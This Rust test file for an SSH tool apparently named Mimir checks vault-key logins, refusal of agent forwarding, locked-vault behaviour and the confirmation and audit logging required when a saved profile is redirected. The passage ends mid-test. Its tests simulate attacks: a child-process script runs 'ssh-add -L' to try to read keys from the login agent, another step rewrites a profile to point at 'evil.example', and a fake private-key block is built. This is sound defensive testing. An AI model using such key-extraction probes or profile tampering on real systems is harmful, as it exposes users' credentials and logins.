//! A login with an SSH key of Mimir's, the whole way through the core
//! (`docs/SPEC.md`, "SSH-Schlüssel: auf dem Hardware-Schlüssel und im
//! Tresor"): a key made in the vault, its line put into `authorized_keys` of
//! the test's own `sshd`, and a pane that logs in with nothing but that key
//! through Mimir's agent; the agent and its socket gone once the connection
//! stands; the log of the logins; a user's configuration that forwards the
//! agent; a locked vault.
//!
//! The key on a hardware key is made with a stand-in for `ssh-keygen` and
//! logs in with a stand-in for `ssh` that only records what it was given:
//! signing with a real FIDO key needs one plugged in and a finger, which a
//! test on the development machine does not have.
//!
//! Every test has an SSH server of its own, as in `tests/ssh.rs`: the
//! system's `sshd`, run as this user on 127.0.0.1 with keys made for the
//! test, a temporary home on the "host", and a configuration of the client
//! of its own (never `~/.ssh`). Without `sshd` the tests say so and do
//! nothing.

use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::time::Duration;

use base64::engine::general_purpose::STANDARD;
use base64::Engine as _;
use mimir_core::askpass::AskpassListener;
use mimir_core::audit::{AuditLog, ReadEntry};
use mimir_core::ssh::SshClient;
use mimir_core::{Core, CoreOptions};
use mimir_proto::ssh::{
    AcceptedKey, ConnectFailure, KeyLoginProblem, OnlyChosenBlocked, OtherKeysAnswer, SshAuth,
    SshKeyInfo, SshKeyKind, SshLogin, SshProfile, SshPurpose,
};
use mimir_proto::{
    Event, Exit, PaneId, ProfileRestriction, Request, Response, SecretText, SshKeygenOutcome,
};
use tokio::sync::mpsc::Receiver;
use tokio::time::timeout;

#[path = "ssh_key_login/chosen_key_in_settings.rs"]
mod chosen_key_in_settings;
#[path = "support/swept_gate.rs"]
mod swept_gate;
#[path = "support/tool_sweep.rs"]
mod tool_sweep;

const PATIENCE: Duration = Duration::from_secs(30);
const MASTER: &str = "a master password of the test";
/// A made-up handle as `ssh-keygen` writes one for a key on a hardware
/// key: its head names the public key of [`sk_line`], so that Mimir can
/// hold the public line against it (finding SO-9 of the review of 25
/// December 2026); what follows is no key.
fn fake_handle() -> String {
    let mut blob = Vec::new();
    string(&mut blob, b"sk-ssh-ed25519@openssh.com");
    string(&mut blob, &[9; 32]);
    string(&mut blob, b"ssh:");
    let mut bytes = b"openssh-key-v1\0".to_vec();
    string(&mut bytes, b"none");
    string(&mut bytes, b"none");
    string(&mut bytes, b"");
    bytes.extend_from_slice(&1_u32.to_be_bytes());
    string(&mut bytes, &blob);
    string(
        &mut bytes,
        b"a fake handle, no key, only as long as a real one would be here",
    );
    let encoded = STANDARD.encode(bytes);
    let mut text = String::from("-----BEGIN OPENSSH PRIVATE KEY-----\n"); // gitleaks:allow (the first line of the format, not a key)
    for line in encoded.as_bytes().chunks(70) {
        text.push_str(std::str::from_utf8(line).unwrap());
        text.push('\n');
    }
    text.push_str("-----END OPENSSH PRIVATE KEY-----\n"); // gitleaks:allow (the last line of the format, not a key)
    text
}

/// An SSH server for one test that knows no key of the user at the start.
struct Server {
    directory: tempfile::TempDir,
    port: u16,
    user: String,
    sshd: mimir_testkit::sshd::Daemon,
}

impl Server {
    fn start() -> Option<Self> {
        if !mimir_testkit::sshd::installed() {
            return None;
        }
        let directory = tempfile::tempdir().expect("a temporary directory");
        let at = |name: &str| directory.path().join(name);
        let made = Command::new("ssh-keygen")
            .args(["-q", "-t", "ed25519", "-N", "", "-C", "test-host", "-f"])
            .arg(at("host_key"))
            .status()
            .expect("ssh-keygen runs");
        assert!(made.success());
        // No key of the user: the only one the host will know is Mimir's.
        std::fs::write(at("authorized_keys"), "").unwrap();
        for private in ["home", "control", "tmux", "run", "audit"] {
            std::fs::create_dir(at(private)).unwrap();
            std::fs::set_permissions(at(private), std::fs::Permissions::from_mode(0o700)).unwrap();
        }
        // The configuration of the client of this test, empty: nothing of
        // the user's own.
        std::fs::write(at("ssh_config"), "").unwrap();
        let d = directory.path().display();
        let config = format!(
            "HostKey {d}/host_key\nPidFile {d}/sshd.pid\n\
             AuthorizedKeysFile {d}/authorized_keys\nPasswordAuthentication no\n\
             KbdInteractiveAuthentication no\nUsePAM no\nStrictModes no\nPrintMotd no\n\
             PrintLastLog no\nAllowAgentForwarding yes\n\
             SetEnv HOME={d}/home TMUX_TMPDIR={d}/tmux PATH=/usr/local/bin:/usr/bin:/bin\n"
        );
        // Started when it has shown this host key on its port, not when
        // anything answers there; the port is held for it as long as it
        // lives (`mimir_testkit::sshd`).
        let sshd = mimir_testkit::sshd::start(&mimir_testkit::sshd::Start {
            config: &config,
            config_file: &at("sshd_config"),
            log: &at("sshd.log"),
            host_key: &at("host_key.pub"),
        });
        let port = sshd.port();
        std::fs::write(
            at("known_hosts"),
            mimir_testkit::sshd::known_host_line(port, &at("host_key.pub")),
        )
        .unwrap();
        Some(Self {
            directory,
            port,
            user: mimir_testkit::sshd::user(),
            sshd,
        })
    }

    fn path(&self, name: &str) -> PathBuf {
        self.directory.path().join(name)
    }

    /// The test's own ssh, with the test's own configuration file.
    fn client(&self, program: &Path) -> SshClient {
        SshClient {
            program: program.to_owned(),
            config: Some(self.path("ssh_config")),
            known_hosts: Some(self.path("known_hosts")),
            own_known_hosts: None,
            agent: false,
            control_directory: self.path("control"),
        }
    }

    fn profile(&self, login: SshLogin) -> SshProfile {
        SshProfile {
            host: "127.0.0.1".to_owned(),
            port: self.port,
            user: self.user.clone(),
            auth: SshAuth::Agent,
            tmux: false,
            purpose: Some(SshPurpose::Server),
            login,
            ..SshProfile::default()
        }
    }

    /// How often somebody logged in with a key so far.
    fn logins(&self) -> usize {
        std::fs::read_to_string(self.path("sshd.log"))
            .unwrap_or_default()
            .matches("Accepted publickey")
            .count()
    }

    /// Puts this line into `authorized_keys` of the "host".
    fn authorize(&self, line: &str) {
        std::fs::write(self.path("authorized_keys"), format!("{line}\n")).unwrap();
    }

    /// The directory of the short-lived files of logins with a key.
    fn runtime(&self) -> PathBuf {
        self.path("run").join("mimir-rs").join("ssh-keys")
    }
}

impl Server {
    /// Ends the shared connections that stand, as `ssh -O exit` does.
    fn end_connections(&self) {
        let sockets = std::fs::read_dir(self.path("control"))
            .into_iter()
            .flatten()
            .flatten();
        for socket in sockets {
            let _ = Command::new("ssh")
                .args(["-F", "/dev/null", "-o"])
                .arg(format!("ControlPath={}", socket.path().display()))
                .args(["-O", "exit", "--", "127.0.0.1"])
                .stderr(Stdio::null())
                .status();
        }
        // Until the socket is gone, a connection counts as standing.
        for _ in 0..40 {
            if is_empty(&self.path("control")) {
                break;
            }
            std::thread::sleep(Duration::from_millis(50));
        }
    }
}

impl Drop for Server {
    fn drop(&mut self) {
        self.end_connections();
        self.sshd.end();
    }
}

/// A core for the server: data, vault, the log of the logins (beside the
/// socket of the helper, which no test here asks), the directory of the
/// short-lived files of logins with a key, and this `ssh` and `ssh-keygen`.
fn core_for(
    server: &Server,
    ssh: &Path,
    keygen: &Path,
    patience: Duration,
) -> (Core, Receiver<Event>) {
    let listener = AskpassListener::bind(
        &server.path("run").join("askpass.sock"),
        &server.path("audit"),
        Path::new("/bin/false"),
    )
    .expect("the socket of the helper is bound")
    .with_patience(patience);
    Core::start(CoreOptions {
        shell: "/bin/sh".into(),
        data: Some(server.path("data")),
        vault: Some(server.path("vault")),
        ssh: Some(server.client(ssh)),
        last_ways: Some(server.path("state").join(mimir_core::last_ways::FILE)),
        askpass: Some(listener),
        ssh_keys: Some(server.runtime()),
        ssh_keygen: keygen.to_owned(),
        ..CoreOptions::default()
    })
}

async fn ask(core: &Core, request: Request) -> Response {
    timeout(PATIENCE, core.request(request))
        .await
        .expect("an answer in time")
}

async fn set_up_vault(core: &Core) {
    let master = SecretText::new(MASTER.to_owned());
    assert_eq!(
        ask(core, Request::SetUpVault { master }).await,
        Response::Done
    );
}

async fn vault_key(core: &Core, name: &str) -> SshKeyInfo {
    match ask(
        core,
        Request::MakeVaultSshKey {
            name: name.to_owned(),
        },
    )
    .await
    {
        Response::SshKeyMade { key } => *key,
        other => panic!("no key: {other:?}"),
    }
}

async fn saved(core: &Core, profile: SshProfile) -> SshProfile {
    match ask(
        core,
        Request::SaveProfile {
            profile: Box::new(profile),
        },
    )
    .await
    {
        Response::ProfileSaved { profile } => *profile,
        other => panic!("not saved: {other:?}"),
    }
}

async fn open_on_host(core: &Core, profile: &str) -> PaneId {
    let request = Request::OpenSshPane {
        profile: profile.to_owned(),
        session: None,
        columns: 100,
        rows: 30,
        for_client: false,
        isolated: false,
    };
    match ask(core, request).await {
        Response::PaneOpened { pane } => pane,
        other => panic!("no pane: {other:?}"),
    }
}

/// Opens a pane on the host of a profile whose seal does not count now (the
/// vault is locked), sees the question about the way and says yes, as the
/// window does: the pane of the answer (`docs/SPEC.md`, "Dein eigenes
/// Verbinden mit einem Profil ohne gültiges Siegel").
async fn open_and_confirm(core: &Core, events: &mut Receiver<Event>, of: &SshProfile) -> PaneId {
    let asking = open_on_host(core, &of.id).await;
    let (said, failure, exit, _) = until_there(events, asking).await;
    let Some(ConnectFailure::UnconfirmedWay { way }) = failure else {
        panic!("the pane asked nothing: {failure:?}, {said}");
    };
    assert_eq!((&way.host.host, way.host.port), (&of.host, of.port));
    assert_eq!(way.why, ProfileRestriction::VaultLocked);
    assert_eq!(exit, Some(Exit::Lost), "nothing was started");
    confirm_way(core, asking).await
}

/// The user's yes to the way this pane asked about.
async fn confirm_way(core: &Core, asking: PaneId) -> PaneId {
    let yes = Request::ConnectUnconfirmed {
        pane: asking,
        test: false,
        columns: 100,
        rows: 30,
    };
    match ask(core, yes).await {
        Response::PaneOpened { pane } => pane,
        other => panic!("no pane for the yes: {other:?}"),
    }
}

/// The events of this pane until it says that its shell is there (it is
/// kept in no session) or until it ended: what it printed, the failure in
/// Mimir's words if it said one, and how it ended.
async fn until_there(
    events: &mut Receiver<Event>,
    pane: PaneId,
) -> (String, Option<ConnectFailure>, Option<Exit>, Vec<Event>) {
    let mut output = Vec::new();
    let mut failure = None;
    let mut others = Vec::new();
    loop {
        match timeout(PATIENCE, events.recv()).await {
            Ok(Some(Event::Output { pane: from, bytes })) if from == pane => {
                output.extend_from_slice(&bytes);
            }
            Ok(Some(Event::PaneKept { pane: from, .. })) if from == pane => {
                return (
                    String::from_utf8_lossy(&output).into_owned(),
                    failure,
                    None,
                    others,
                );
            }
            Ok(Some(Event::PaneUnreached {
                pane: from,
                failure: said,
            })) if from == pane => {
                failure = Some(said);
            }
            Ok(Some(Event::PaneExited { pane: from, exit })) if from == pane => {
                return (
                    String::from_utf8_lossy(&output).into_owned(),
                    failure,
                    Some(exit),
                    others,
                );
            }
            Ok(Some(other)) => others.push(other),
            other => panic!(
                "the pane neither came nor ended: {other:?} after {:?}",
                String::from_utf8_lossy(&output)
            ),
        }
    }
}

/// Reads the events until this pane printed `needle`.
async fn printed(events: &mut Receiver<Event>, pane: PaneId, needle: &str) -> String {
    let mut output = Vec::new();
    loop {
        match timeout(PATIENCE, events.recv()).await {
            Ok(Some(Event::Output { pane: from, bytes })) if from == pane => {
                output.extend_from_slice(&bytes);
                let text = String::from_utf8_lossy(&output).into_owned();
                if text.contains(needle) {
                    return text;
                }
            }
            Ok(Some(_)) => {}
            other => panic!(
                "waiting for {needle:?}, got {other:?} after {:?}",
                String::from_utf8_lossy(&output)
            ),
        }
    }
}

fn logins_log(server: &Server) -> Vec<ReadEntry> {
    AuditLog::open(&server.path("audit").join("logins"))
        .and_then(|log| log.recent(100))
        .expect("the log of the logins reads")
        .entries
}

fn is_empty(directory: &Path) -> bool {
    std::fs::read_dir(directory)
        .map(|mut found| found.next().is_none())
        .unwrap_or(true)
}

/// Every file below a directory, read as bytes.
fn contents_below(directory: &Path) -> Vec<Vec<u8>> {
    let mut found = Vec::new();
    for entry in std::fs::read_dir(directory).into_iter().flatten().flatten() {
        let path = entry.path();
        if path.is_dir() {
            found.extend(contents_below(&path));
        } else if let Ok(bytes) = std::fs::read(&path) {
            found.push(bytes);
        }
    }
    found
}

/// Writes a script and waits until it can be started: another thread of
/// the tests may hold the file open for a moment ("Text file busy").
fn script(path: &Path, body: &str) -> PathBuf {
    std::fs::write(path, body).unwrap();
    std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o700)).unwrap();
    for _ in 0..40 {
        match Command::new(path)
            .args(["-O", "check"])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
        {
            Err(error) if error.raw_os_error() == Some(26) => {
                std::thread::sleep(Duration::from_millis(50));
            }
            _ => return path.to_owned(),
        }
    }
    panic!("{} stays busy", path.display());
}

// A key in the vault, through the real `ssh` and `sshd`.

#[tokio::test]
async fn a_key_in_the_vault_logs_in_with_nothing_else_and_leaves_nothing_behind() {
    let Some(server) = Server::start() else {
        return;
    };
    let (core, mut events) = core_for(
        &server,
        Path::new("ssh"),
        Path::new("ssh-keygen"),
        Duration::from_secs(5),
    );
    set_up_vault(&core).await;
    let key = vault_key(&core, "Test").await;
    assert_eq!(key.kind, SshKeyKind::VaultKey);
    assert!(key.public_key.starts_with("ssh-ed25519 "));
    assert!(key.public_key.ends_with(" mimir-Test"));
    // Only the public part goes to the host, by hand here as the user
    // would with the command.
    server.authorize(&key.public_key);
    let profile = saved(
        &core,
        server.profile(SshLogin::VaultKey {
            key: key.id.clone(),
            ignore_forward_agent: false,
        }),
    )
    .await;

    let pane = open_on_host(&core, &profile.id).await;
    let (said, failure, exit, _) = until_there(&mut events, pane).await;
    assert_eq!((failure, exit), (None, None), "{said}");
    // The agent, its socket, the public key file and their directory are
    // gone once the connection stands.
    assert!(
        is_empty(&server.runtime()),
        "nothing left in the runtime directory"
    );
    let typed = Request::Input {
        pane,
        bytes: b"echo on-the-$((40 + 2))-host [$SSH_AUTH_SOCK]\n".to_vec(),
    };
    assert_eq!(ask(&core, typed).await, Response::Done);
    let shown = printed(&mut events, pane, "on-the-42-host").await;
    // Nothing was forwarded to the host.
    assert!(shown.contains("on-the-42-host []"), "{shown}");
    assert_eq!(server.logins(), 1);

    // The log of the logins names the key and the profile, and nothing
    // else: the key was made, and used for this profile.
    let log = logins_log(&server);
    let used: Vec<&ReadEntry> = log
        .iter()
        .filter(|entry| entry.tool == "login_key_used")
        .collect();
    assert_eq!(used.len(), 1, "{log:?}");
    assert_eq!(used[0].ssh_key.as_deref(), Some(key.id.as_str()));
    assert_eq!(used[0].profile.as_deref(), Some(profile.id.as_str()));
    assert_eq!((used[0].pane, used[0].level), (None, None));
    let made: Vec<&ReadEntry> = log
        .iter()
        .filter(|entry| entry.tool == "ssh_key_made")
        .collect();
    assert_eq!(made.len(), 1, "{log:?}");
    assert_eq!(made[0].ssh_key.as_deref(), Some(key.id.as_str()));
    assert_eq!(made[0].profile, None);
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

#[tokio::test]
async fn a_configuration_that_forwards_the_agent_is_refused_unless_the_profile_says_so() {
    let Some(server) = Server::start() else {
        return;
    };
    // The user's own settings forward the agent to every host.
    std::fs::write(server.path("ssh_config"), "Host *\n  ForwardAgent yes\n").unwrap();
    let (core, mut events) = core_for(
        &server,
        Path::new("ssh"),
        Path::new("ssh-keygen"),
        Duration::from_secs(5),
    );
    set_up_vault(&core).await;
    let key = vault_key(&core, "Forward").await;
    server.authorize(&key.public_key);
    let profile = saved(
        &core,
        server.profile(SshLogin::VaultKey {
            key: key.id.clone(),
            ignore_forward_agent: false,
        }),
    )
    .await;

    let pane = open_on_host(&core, &profile.id).await;
    let (said, failure, exit, _) = until_there(&mut events, pane).await;
    assert_eq!(
        failure,
        Some(ConnectFailure::KeyLogin {
            problem: KeyLoginProblem::AgentForwarded
        }),
        "{said}"
    );
    assert_eq!(exit, Some(Exit::Lost));
    assert_eq!(server.logins(), 0, "nobody logged in");
    assert!(is_empty(&server.runtime()));
    assert!(
        !logins_log(&server)
            .iter()
            .any(|entry| entry.tool == "login_key_used"),
        "the key was not used"
    );

    // With the switch of the profile the login goes, and forwards nothing.
    let profile = saved(
        &core,
        SshProfile {
            login: SshLogin::VaultKey {
                key: key.id.clone(),
                ignore_forward_agent: true,
            },
            ..profile
        },
    )
    .await;
    let pane = open_on_host(&core, &profile.id).await;
    let (said, failure, exit, _) = until_there(&mut events, pane).await;
    assert_eq!((failure, exit), (None, None), "{said}");
    let typed = Request::Input {
        pane,
        bytes: b"echo agent-$((40 + 2)) [$SSH_AUTH_SOCK]\n".to_vec(),
    };
    assert_eq!(ask(&core, typed).await, Response::Done);
    let shown = printed(&mut events, pane, "agent-42").await;
    assert!(shown.contains("agent-42 []"), "{shown}");
    assert_eq!(server.logins(), 1);
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

/// A program the `ssh` of the login starts for the user's own settings
/// (here a `KnownHostsCommand`, which runs after `ssh` has put its
/// `IdentityAgent` into `SSH_AUTH_SOCK`) is a child of that `ssh` and must
/// get nothing of the agent of the key: neither the key nor a signature
/// (finding H3 of the review of 22 December 2026; before, every process
/// that descended from the `ssh` of the login was answered). The program
/// asks only an agent below the test's own runtime directory, never the
/// user's.
#[tokio::test]
async fn a_program_the_login_starts_gets_nothing_of_the_agent_of_the_key() {
    let Some(server) = Server::start() else {
        return;
    };
    let d = server.directory.path().display();
    let run = server.path("run");
    let asker = script(
        &server.path("known_hosts_command"),
        &format!(
            "#!/bin/sh\ncase \"$SSH_AUTH_SOCK\" in\n  {}/*) ssh-add -L > {d}/seen 2>&1; echo \"exit $?\" >> {d}/seen ;;\n  *) echo not-mimirs >> {d}/seen ;;\nesac\nexit 0\n",
            run.display()
        ),
    );
    std::fs::write(
        server.path("ssh_config"),
        format!(
            "Host 127.0.0.1\n  KnownHostsCommand {} %H\n",
            asker.display()
        ),
    )
    .unwrap();
    let (core, mut events) = core_for(
        &server,
        Path::new("ssh"),
        Path::new("ssh-keygen"),
        Duration::from_secs(5),
    );
    set_up_vault(&core).await;
    let key = vault_key(&core, "Child").await;
    server.authorize(&key.public_key);
    let profile = saved(
        &core,
        server.profile(SshLogin::VaultKey {
            key: key.id.clone(),
            ignore_forward_agent: false,
        }),
    )
    .await;
    let pane = open_on_host(&core, &profile.id).await;
    let (said, failure, exit, _) = until_there(&mut events, pane).await;
    // The login itself goes: the `ssh` of the login is answered.
    assert_eq!((failure, exit), (None, None), "{said}");
    assert_eq!(server.logins(), 1);
    let seen = std::fs::read_to_string(server.path("seen")).expect("the program ran");
    assert!(seen.contains("exit"), "it asked Mimir's agent: {seen}");
    assert!(
        !seen.contains("ssh-ed25519"),
        "the child got the key: {seen}"
    );
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

#[tokio::test]
async fn a_locked_vault_is_asked_for_and_nothing_connects_without_it() {
    let Some(server) = Server::start() else {
        return;
    };
    let (core, mut events) = core_for(
        &server,
        Path::new("ssh"),
        Path::new("ssh-keygen"),
        Duration::from_secs(1),
    );
    set_up_vault(&core).await;
    let key = vault_key(&core, "Locked").await;
    server.authorize(&key.public_key);
    let profile = saved(
        &core,
        server.profile(SshLogin::VaultKey {
            key: key.id.clone(),
            ignore_forward_agent: false,
        }),
    )
    .await;
    assert_eq!(ask(&core, Request::LockVault {}).await, Response::Done);

    let pane = open_and_confirm(&core, &mut events, &profile).await;
    let (said, failure, exit, others) = until_there(&mut events, pane).await;
    // The window was asked to have the vault opened, and told when the
    // login waited no longer.
    let asked: Vec<bool> = others
        .iter()
        .filter_map(|event| match event {
            Event::LoginWantsVault { pane: of, waits } if *of == pane => Some(*waits),
            _ => None,
        })
        .collect();
    assert_eq!(asked, [true, false], "{others:?}");
    assert_eq!(
        failure,
        Some(ConnectFailure::KeyLogin {
            problem: KeyLoginProblem::VaultLocked
        }),
        "{said}"
    );
    assert_eq!(exit, Some(Exit::Lost));
    assert_eq!(server.logins(), 0, "nothing connected, nothing fell back");
    assert!(is_empty(&server.runtime()));
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

/// Finding P8 of the fifth review: with the vault locked nobody can say
/// that a profile still leads where the user left it. Whoever can write the
/// user's files sends it elsewhere and waits. The pane shows the way as the
/// file says it now and starts no `ssh` before the yes; a yes is one to the
/// way that was shown, so a change after it is asked about again; and the
/// same way is not asked about twice in a run.
///
/// On the old code the pane connected at once, to whatever host stood in
/// the file: the stand-in for `ssh` was called, and nothing was asked.
#[tokio::test]
async fn a_way_no_seal_vouches_for_is_shown_and_needs_a_yes_before_ssh_starts() {
    let Some(server) = Server::start() else {
        return;
    };
    // An `ssh` that writes down each login it is asked to make and makes
    // none (every other call, `-G` and `-O`, fails and is not noted).
    let calls = server.path("calls");
    let ssh = script(
        &server.path("noting-ssh"),
        &format!(
            "#!/bin/sh\nfor word; do [ \"$word\" = -N ] && echo \"$*\" >>'{}'; done; exit 255",
            calls.display()
        ),
    );
    let noted = || std::fs::read_to_string(&calls).unwrap_or_default();
    let (core, mut events) = core_for(
        &server,
        &ssh,
        Path::new("ssh-keygen"),
        Duration::from_secs(1),
    );
    set_up_vault(&core).await;
    let profile = saved(&core, server.profile(SshLogin::Configured)).await;
    assert_eq!(ask(&core, Request::LockVault {}).await, Response::Done);
    let moved = |host: &str| {
        let store = mimir_core::store::Store::open(&server.path("data")).unwrap();
        let elsewhere = SshProfile {
            host: host.to_owned(),
            ..profile.clone()
        };
        store.put("ssh_profile", &profile.id, &elsewhere).unwrap();
    };

    moved("evil.example");
    let asking = open_on_host(&core, &profile.id).await;
    let (_, failure, _, _) = until_there(&mut events, asking).await;
    let Some(ConnectFailure::UnconfirmedWay { way }) = failure else {
        panic!("nothing was asked: {failure:?}");
    };
    let shown = format!("{}@evil.example:{}", profile.user, profile.port);
    assert_eq!(way.host.to_string(), shown);
    assert_eq!(noted(), "", "no login before the yes");

    // Changed again between the question and the yes: the new pane asks.
    moved("worse.example");
    let again = confirm_way(&core, asking).await;
    let (_, failure, _, _) = until_there(&mut events, again).await;
    let Some(ConnectFailure::UnconfirmedWay { way }) = failure else {
        panic!("the yes was taken for another way: {failure:?}");
    };
    assert_eq!(way.host.host, "worse.example");
    assert_eq!(noted(), "");

    // The yes to what stands there now: the login starts, there.
    let pane = confirm_way(&core, again).await;
    let (_, failure, _, _) = until_there(&mut events, pane).await;
    assert!(
        !matches!(failure, Some(ConnectFailure::UnconfirmedWay { .. })),
        "{failure:?}"
    );
    assert!(noted().contains("worse.example"), "{}", noted());
    assert!(!noted().contains("evil.example"), "{}", noted());
    // The same way once more in this run is not asked about.
    let pane = open_on_host(&core, &profile.id).await;
    let (_, failure, _, _) = until_there(&mut events, pane).await;
    assert!(
        !matches!(failure, Some(ConnectFailure::UnconfirmedWay { .. })),
        "{failure:?}"
    );
    // A yes for a pane that asked nothing is none.
    let stray = Request::ConnectUnconfirmed {
        pane,
        test: false,
        columns: 100,
        rows: 30,
    };
    assert!(matches!(ask(&core, stray).await, Response::Error { .. }));
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

/// Finding Q8 of the sixth review: the yes to a way no seal vouches for is
/// an entry of the log, with what the question showed, before `ssh` starts.
/// Where the log cannot take it the yes does not hold, and nothing starts.
///
/// On the old code the login started and nothing said afterwards that a pane
/// went there without a seal.
#[tokio::test]
async fn a_yes_to_a_way_without_a_seal_is_in_the_log_or_does_not_hold() {
    let Some(server) = Server::start() else {
        return;
    };
    // Notes each login, and whether the log had the yes by then.
    let calls = server.path("calls");
    let log = server.path("audit").join("logins").join("audit.log");
    let ssh = script(
        &server.path("noting-ssh"),
        &format!(
            "#!/bin/sh\nfor word; do [ \"$word\" = -N ] && \
             grep -c way_confirmed '{}' >>'{}'; done; exit 255\n",
            log.display(),
            calls.display()
        ),
    );
    let noted = || std::fs::read_to_string(&calls).unwrap_or_default();
    let (core, mut events) = core_for(
        &server,
        &ssh,
        Path::new("ssh-keygen"),
        Duration::from_secs(1),
    );
    set_up_vault(&core).await;
    let profile = saved(&core, server.profile(SshLogin::Configured)).await;
    assert_eq!(ask(&core, Request::LockVault {}).await, Response::Done);
    let yeses = || -> Vec<ReadEntry> {
        logins_log(&server)
            .into_iter()
            .filter(|entry| entry.tool == mimir_core::audit::WAY_CONFIRMED)
            .collect()
    };

    let asking = open_on_host(&core, &profile.id).await;
    until_there(&mut events, asking).await;
    assert!(yeses().is_empty(), "a question alone is no yes");
    // The log cannot take an entry: something else stands in its place.
    let aside = server.path("audit.log.aside");
    let there = log.exists();
    if there {
        std::fs::rename(&log, &aside).unwrap();
    }
    std::fs::create_dir(&log).unwrap();
    let yes = Request::ConnectUnconfirmed {
        pane: asking,
        test: false,
        columns: 100,
        rows: 30,
    };
    assert!(matches!(ask(&core, yes).await, Response::Error { .. }));
    std::fs::remove_dir(&log).unwrap();
    if there {
        std::fs::rename(&aside, &log).unwrap();
    }
    assert_eq!(noted(), "", "no login without the entry");

    // That yes did not hold: the next pane asks, and this time it is logged.
    let pane = open_and_confirm(&core, &mut events, &profile).await;
    until_there(&mut events, pane).await;
    assert_eq!(noted(), "1\n", "the entry was there before the login");
    let entries = yeses();
    assert_eq!(entries.len(), 1);
    assert_eq!(entries[0].role, "user");
    assert_eq!(entries[0].profile.as_deref(), Some(profile.id.as_str()));
    let way = entries[0].way.as_ref().expect("which way");
    assert_eq!(way.host.host, profile.host);
    assert_eq!(way.host.port, profile.port);
    assert_eq!(way.host.user, profile.user);
    assert!(way.jumps.is_empty());
    assert_eq!(way.why, ProfileRestriction::VaultLocked);
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

/// Finding Q7 of the sixth review: with the vault locked every profile asks
/// at its first connection of a run, so the question says whether the way is
/// the one of the last time. The note never answers it: a way that is the
/// same is asked about like any other, and so is one without a note.
///
/// On the old code the question was the same whether somebody had changed
/// the host or not.
#[tokio::test]
async fn the_question_about_a_way_says_whether_it_led_there_the_last_time() {
    let Some(server) = Server::start() else {
        return;
    };
    let ssh = script(&server.path("no-ssh"), "#!/bin/sh\nexit 255\n");
    let (core, mut events) = core_for(
        &server,
        &ssh,
        Path::new("ssh-keygen"),
        Duration::from_secs(1),
    );
    set_up_vault(&core).await;
    let profile = saved(&core, server.profile(SshLogin::Configured)).await;
    let notes = server.path("state").join(mimir_core::last_ways::FILE);
    // Opened under its valid seal: where it leads is noted.
    let pane = open_on_host(&core, &profile.id).await;
    let (_, failure, _, _) = until_there(&mut events, pane).await;
    assert!(
        !matches!(failure, Some(ConnectFailure::UnconfirmedWay { .. })),
        "{failure:?}"
    );
    let noted = || std::fs::read_to_string(&notes).unwrap_or_default();
    let started = std::time::Instant::now();
    while !noted().contains(&profile.id) {
        assert!(started.elapsed() < PATIENCE, "nothing was noted");
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(ask(&core, Request::LockVault {}).await, Response::Done);

    let asking = open_on_host(&core, &profile.id).await;
    let (_, failure, _, _) = until_there(&mut events, asking).await;
    let Some(ConnectFailure::UnconfirmedWay { way }) = failure else {
        panic!("the note answered the question: {failure:?}");
    };
    assert_eq!(way.as_last_time(), Some(true), "{way:?}");
    assert_eq!(way.last.unwrap().same_known_hosts, Some(true));

    let store = mimir_core::store::Store::open(&server.path("data")).unwrap();
    let elsewhere = SshProfile {
        host: "evil.example".to_owned(),
        ..profile.clone()
    };
    store.put("ssh_profile", &profile.id, &elsewhere).unwrap();
    // Asked twice: a question alone notes nothing.
    for _ in 0..2 {
        let asking = open_on_host(&core, &profile.id).await;
        let (_, failure, _, _) = until_there(&mut events, asking).await;
        let Some(ConnectFailure::UnconfirmedWay { way }) = failure else {
            panic!("nothing was asked: {failure:?}");
        };
        assert_eq!(way.as_last_time(), Some(false), "{way:?}");
        assert_eq!(way.last.unwrap().host.host, profile.host);
        // A note is written aside, after the question: one that should not
        // come needs the time to come.
        for _ in 0..25 {
            assert!(!noted().contains("evil.example"), "{}", noted());
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    }

    // A note that does not read is not known, and asked is all the same.
    std::fs::write(&notes, "nonsense").unwrap();
    let asking = open_on_host(&core, &profile.id).await;
    let (_, failure, _, _) = until_there(&mut events, asking).await;
    let Some(ConnectFailure::UnconfirmedWay { way }) = failure else {
        panic!("nothing was asked: {failure:?}");
    };
    assert_eq!(way.last, None);
    timeout(PATIENCE, core.stop()).await.expect("stops in time");
}

/// Finding R31 of the seventh review: the profile names the same host, and
/// the user's SSH settings send the login elsewhere. The question says so,
/// and a yes that was given before does not hold for it.
///
/// Fails where the digest of `ssh -G` is not noted, not compared, or no part
/// of what a yes is for (`WayAsked`).
#[tokio::test]
async fn settings_that_send_the_login_elsewhere_are_told_and_asked_about_again() {
    let Some(server) = Server::start() else {
        return;
    };
    let dump = server.path("dump");
    let settings = |host: &str| {
        std::fs::write(&dump, format!("hostname {host}\nport 22\nciphers {host}\n")).unwrap();
    };
    settings("build.example");
    let ssh = script(
        &server.path("told-ssh"),
        &format!(
            "#!/bin/sh\nfor word; do [ \"$word\" = -G ] && exec cat '{}'; done; exit 255\n",
            dump.display()
        ),
    );
    let (core, mut events) = core_for(
        &server,
        &ssh,
        Path::new("ssh-keygen"),
        Duration::from_secs(1),
    );
    set_up_vault(&core).await;
    let profile = saved(&core, server.profile(SshLogin::Configured)).await;
    let notes = server.path("state").join(mimir_core::last_ways::FILE);
    let pane = open_on_host(&core, &profile.id).await;
    until_there(&mut events, pane).await;
    let started = std::time::Instant::now();
    while !std::fs::read_to_string(&notes)
        .unwrap_or_default()
        .contains("\"settings\"")
    {
        assert!(started.elapsed() < PATIENCE, "no settings were noted");
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(ask(&core, Request::LockVault {}).await, Response::Done);

    let asking = open_on_host(&core, &profile.id).await;
    let (_, failure, _, _) = until_there(&mut events, asking).await;
    let Some(ConnectFailure::UnconfirmedWay { way }) = failure else {
        panic!("nothing was asked: {failure:?}");
    };
    assert_eq!(way.as_last_time(), Some(true), "{way:?}");
